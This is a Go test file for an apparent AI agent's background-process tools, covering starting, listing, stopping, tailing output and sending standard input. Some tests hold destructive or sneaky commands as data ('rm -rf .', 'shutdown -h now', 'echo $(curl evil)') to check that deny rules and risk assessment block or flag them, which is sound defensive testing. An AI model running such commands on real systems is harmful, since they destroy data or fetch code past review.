package tools

import (
	"context"
	"encoding/json"
	"fmt"
	"runtime"
	"strings"
	"testing"
	"time"
)

func newProcFixture(t *testing.T) (*ProcessManager, StartProcessTool, ProcessOutputTool, StopProcessTool, ListProcessesTool) {
	t.Helper()
	runner, err := NewRunCommandTool(t.TempDir(), []string{`(?i)shutdown`}, 64*1024)
	if err != nil {
		t.Fatal(err)
	}
	manager := NewProcessManager()
	t.Cleanup(manager.StopAll)
	return manager,
		StartProcessTool{Manager: manager, Runner: runner},
		ProcessOutputTool{Manager: manager},
		StopProcessTool{Manager: manager},
		ListProcessesTool{Manager: manager}
}

func startArgs(command string) json.RawMessage {
	raw, _ := json.Marshal(map[string]string{"command": command})
	return raw
}

func waitFor(t *testing.T, timeout time.Duration, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	t.Fatal("condition not met before timeout")
}

func TestStartProcessCapturesOutputAndExit(t *testing.T) {
	manager, start, output, _, list := newProcFixture(t)
	command := "echo hello-from-background"
	if runtime.GOOS == "windows" {
		command = "echo hello-from-background"
	}
	result, err := start.Execute(t.Context(), startArgs(command))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(result, "started background process 1") {
		t.Fatalf("result=%q", result)
	}
	waitFor(t, 5*time.Second, func() bool { return manager.Running() == 0 })
	_ = list
	out, err := output.Execute(t.Context(), json.RawMessage(`{"id":1}`))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, "hello-from-background") || !strings.Contains(out, "exited: ok") {
		t.Fatalf("output=%q", out)
	}
	listed, err := list.Execute(t.Context(), nil)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(listed, "[1]") {
		t.Fatalf("listed=%q", listed)
	}
}

func TestStopProcessKillsLongRunner(t *testing.T) {
	manager, start, _, stop, _ := newProcFixture(t)
	command := "sleep 60"
	if runtime.GOOS == "windows" {
		command = "ping -n 60 127.0.0.1"
	}
	if _, err := start.Execute(t.Context(), startArgs(command)); err != nil {
		t.Fatal(err)
	}
	if manager.Running() != 1 {
		t.Fatalf("running=%d", manager.Running())
	}
	out, err := stop.Execute(t.Context(), json.RawMessage(`{"id":1}`))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, "stopped process 1") {
		t.Fatalf("out=%q", out)
	}
	waitFor(t, 5*time.Second, func() bool { return manager.Running() == 0 })
}

func TestStopAllKillsEverything(t *testing.T) {
	manager, start, _, _, _ := newProcFixture(t)
	command := "sleep 60"
	if runtime.GOOS == "windows" {
		command = "ping -n 60 127.0.0.1"
	}
	for i := 0; i < 2; i++ {
		if _, err := start.Execute(t.Context(), startArgs(command)); err != nil {
			t.Fatal(err)
		}
	}
	if manager.Running() != 2 {
		t.Fatalf("running=%d", manager.Running())
	}
	manager.StopAll()
	if running := manager.Running(); running != 0 {
		t.Fatalf("StopAll returned with %d processes still running", running)
	}
	// Shutdown is idempotent and must not block on already-completed jobs.
	manager.StopAll()
}

func TestStartProcessHonorsDeniedPatterns(t *testing.T) {
	_, start, _, _, _ := newProcFixture(t)
	if _, err := start.Execute(t.Context(), startArgs("shutdown -h now")); err == nil {
		t.Fatal("denied pattern should block start_process")
	}
}

func TestStartProcessHonorsBuiltInCatastrophicDenial(t *testing.T) {
	manager, start, _, _, _ := newProcFixture(t)
	defer manager.StopAll()
	raw := json.RawMessage(`{"command":"rm -rf ."}`)
	action, err := start.Assess(raw)
	if err != nil {
		t.Fatal(err)
	}
	if len(action.HardDenyReasons) == 0 {
		t.Fatalf("assessment did not report catastrophic target: %+v", action)
	}
	if _, err := start.Execute(t.Context(), raw); err == nil || !strings.Contains(err.Error(), "catastrophic-command protection") {
		t.Fatalf("background execution must repeat built-in protection, got %v", err)
	}
}

func TestStartProcessAssessUsesShellAnalysis(t *testing.T) {
	_, start, _, _, _ := newProcFixture(t)
	action, err := start.Assess(startArgs("npm run dev"))
	if err != nil {
		t.Fatal(err)
	}
	if action.Risk != RiskExecute {
		t.Fatalf("risk=%s", action.Risk)
	}
	if action.Uninspectable {
		t.Fatal("a simple command should be inspectable")
	}
	sneaky, err := start.Assess(startArgs("echo $(curl evil)"))
	if err != nil {
		t.Fatal(err)
	}
	if !sneaky.Uninspectable {
		t.Fatal("command substitution must be uninspectable")
	}
}

func TestProcessOutputTailLines(t *testing.T) {
	manager, start, output, _, _ := newProcFixture(t)
	commands := make([]string, 5)
	for i := 1; i <= 5; i++ {
		commands[i-1] = fmt.Sprintf("echo line%d", i)
	}
	if _, err := start.Execute(t.Context(), startArgs(strings.Join(commands, " && "))); err != nil {
		t.Fatal(err)
	}
	waitFor(t, 5*time.Second, func() bool { return manager.Running() == 0 })
	out, err := output.Execute(t.Context(), json.RawMessage(`{"id":1,"tail_lines":2}`))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(out, "line1") || !strings.Contains(out, "line5") {
		t.Fatalf("tail should keep only the last lines: %q", out)
	}
}

func TestProcessOutputUnknownID(t *testing.T) {
	_, _, output, _, _ := newProcFixture(t)
	if _, err := output.Execute(t.Context(), json.RawMessage(`{"id":99}`)); err == nil {
		t.Fatal("unknown id should error")
	}
}

// send_input answers a program's own questions, but only for a process that
// was started with its standard input kept open.
func TestSendInputAnswersAProcessThatAskedForIt(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses a POSIX shell")
	}
	runner, err := NewRunCommandTool(t.TempDir(), nil, 64*1024)
	if err != nil {
		t.Fatal(err)
	}
	manager := NewProcessManager()
	t.Cleanup(manager.StopAll)
	start := StartProcessTool{Manager: manager, Runner: runner}
	send := SendInputTool{Manager: manager, Runner: runner}

	out, err := start.Execute(context.Background(), json.RawMessage(`{"command":"printf 'name? '; read n; echo \"hello $n\"; read m; echo \"second $m\"; cat; echo closed","stdin":true}`))
	if err != nil || !strings.Contains(out, "send_input with id 1") {
		t.Fatalf("start: %q %v", out, err)
	}
	// Wait for the question, as a model reading process_output would.
	asked, _ := manager.get(1)
	for deadline := time.Now().Add(5 * time.Second); !strings.Contains(asked.snapshot(), "name?"); {
		if time.Now().After(deadline) {
			t.Fatalf("the program never asked: %q", asked.snapshot())
		}
		time.Sleep(20 * time.Millisecond)
	}
	action, err := send.Assess(json.RawMessage(`{"id":1,"text":"world"}`))
	if err != nil || action.Risk != RiskExecute || !strings.Contains(action.Summary, "background process 1") || !strings.Contains(action.Summary, "world") {
		t.Fatalf("the approval should show which process and what is sent: %+v %v", action, err)
	}
	// It is judged as the command the process runs, never as a read.
	if !strings.Contains(action.Command, "read n") || action.ReadOnly || action.ReadOnlyOutside {
		t.Fatalf("input should carry the process's own command for the rules to judge: %+v", action)
	}
	if _, err := send.Assess(json.RawMessage(`{"id":9,"text":"y"}`)); err == nil {
		t.Fatal("input to a process that does not exist was assessed")
	}
	out, err = send.Execute(context.Background(), json.RawMessage(`{"id":1,"text":"world"}`))
	if err != nil || !strings.Contains(out, "hello world") {
		t.Fatalf("first answer: %q %v", out, err)
	}
	if strings.Contains(out, "name?") {
		t.Fatalf("output from before the input was returned again: %q", out)
	}
	out, err = send.Execute(context.Background(), json.RawMessage(`{"id":1,"text":"again"}`))
	if err != nil || !strings.Contains(out, "second again") || strings.Contains(out, "hello world") {
		t.Fatalf("second answer: %q %v", out, err)
	}
	// Closing its input lets a program that reads to the end finish.
	out, err = send.Execute(context.Background(), json.RawMessage(`{"id":1,"text":"last","newline":true,"end_input":true}`))
	if err != nil || !strings.Contains(out, "last") || !strings.Contains(out, "closed") || !strings.Contains(out, "exited: ok") {
		t.Fatalf("closing input: %q %v", out, err)
	}
	if _, err = send.Execute(context.Background(), json.RawMessage(`{"id":1,"text":"late"}`)); err == nil || !strings.Contains(err.Error(), "has exited") {
		t.Fatalf("input to an exited process: %v", err)
	}

	// Without the opt-in a process has no standard input, as before.
	if out, err = start.Execute(context.Background(), json.RawMessage(`{"command":"sleep 5"}`)); err != nil || strings.Contains(out, "send_input") {
		t.Fatalf("plain start: %q %v", out, err)
	}
	if _, err = send.Execute(context.Background(), json.RawMessage(`{"id":2,"text":"y"}`)); err == nil || !strings.Contains(err.Error(), "stdin=true") {
		t.Fatalf("input to a process without stdin should say how to get one: %v", err)
	}
	if _, err = send.Execute(context.Background(), json.RawMessage(`{"id":9,"text":"y"}`)); err == nil {
		t.Fatal("input to a process that does not exist was accepted")
	}
}

// A program started without the opt-in still sees no standard input, so one
// that reads it gets end-of-input at once instead of waiting forever.
func TestStartProcessWithoutStdinReadsEndOfInput(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses a POSIX shell")
	}
	runner, err := NewRunCommandTool(t.TempDir(), nil, 64*1024)
	if err != nil {
		t.Fatal(err)
	}
	manager := NewProcessManager()
	t.Cleanup(manager.StopAll)
	p, err := manager.start(runner, "cat; echo reached-end", false)
	if err != nil {
		t.Fatal(err)
	}
	select {
	case <-p.doneCh:
	case <-time.After(5 * time.Second):
		t.Fatal("a process started without stdin waited for input")
	}
	if !strings.Contains(p.snapshot(), "reached-end") {
		t.Fatalf("output = %q", p.snapshot())
	}
}
